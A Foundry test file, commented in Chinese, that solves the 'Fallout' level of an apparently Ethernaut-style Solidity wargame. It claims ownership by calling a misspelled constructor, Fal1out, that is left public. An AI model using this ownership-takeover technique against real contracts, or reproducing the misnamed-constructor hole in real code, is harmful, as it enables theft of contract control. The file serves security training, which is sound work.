// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";

// 只声明接口，不 import 0.6 源码 —— 0.8 测试文件无法 import 0.6 合约（pragma 冲突）
interface IFallout {
    function Fal1out() external payable;
    function owner() external view returns (address);
}

interface IFalloutFactory {
    function createInstance(address _player) external payable returns (address);
    function validateInstance(address payable _instance, address _player) external view returns (bool);
}

// Level 2: Fallout
// Fal1out（数字 1）≠ Fallout（字母 l）——"构造函数"拼错名，退化成公共函数
contract Level02_Fallout_Test is Test {
    address public player = makeAddr("player");
    IFalloutFactory public factory;
    IFallout public instance;

    function setUp() public {
        // 审计技巧：用 vm.getCode 取已编译的 0.6 合约字节码，绕过 pragma 版本冲突
        bytes memory code = vm.getCode("src/levels/FalloutFactory.sol:FalloutFactory");
        address addr;
        assembly {
            addr := create(0, add(code, 0x20), mload(code))
        }
        require(addr != address(0), "deploy factory failed");
        factory = IFalloutFactory(addr);
        instance = IFallout(factory.createInstance(player));
    }

    function test_Solve() public {
        // 开局：合约没有真正的构造函数，owner 无人认领
        assertEq(instance.owner(), address(0), "owner should start unclaimed");

        // 攻击：调用拼错名的"构造函数"——它只是个 public 函数，谁都能调
        vm.prank(player);
        instance.Fal1out();

        // 通关：owner 被我们认领
        assertEq(instance.owner(), player, "ownership not taken");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 2 not cleared"
        );
    }
}
